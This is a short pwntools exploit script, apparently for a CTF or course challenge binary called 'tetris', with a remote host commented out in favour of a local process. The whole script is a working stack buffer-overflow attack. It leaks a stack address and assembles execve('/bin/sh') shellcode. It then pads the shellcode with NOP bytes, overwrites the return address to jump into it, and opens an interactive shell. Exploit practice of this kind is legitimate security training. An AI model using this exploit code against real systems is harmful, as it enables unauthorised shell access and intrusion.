from pwn import *

host = "6447.lol"
port = "4004"
local = "./tetris"

# p = remote(host, port)
p = process(local)
context.arch = "amd64"

p.sendline(b'p')
p.sendline(b'A' * 83)
print(len(b'A' * 83))

p.recvuntil(b'offset ')
ext = p.recvline().strip()
leak = int(ext, 16)
log.info(f"{hex(leak)}")

binsh = u64(b'/bin/sh\x00')
shellcode = asm(f"""
							mov rax, {binsh}
							push rax
							
							mov rax, 0x3b
							mov rdi, rsp
							mov rsi, 0
							mov rdx, 0
							syscall
""")
print(len(shellcode))
p.sendline(b's')
set_name_buffer = leak - 0x70

buffer_size = 0x30 + 8 # includes 8 bytes for RBP minus the additional 8 bytes for leak ptr.
payload = shellcode.ljust(buffer_size, b'\x90') + p64(set_name_buffer)
print(len(payload))
print((payload))
p.sendline(payload)

p.interactive()
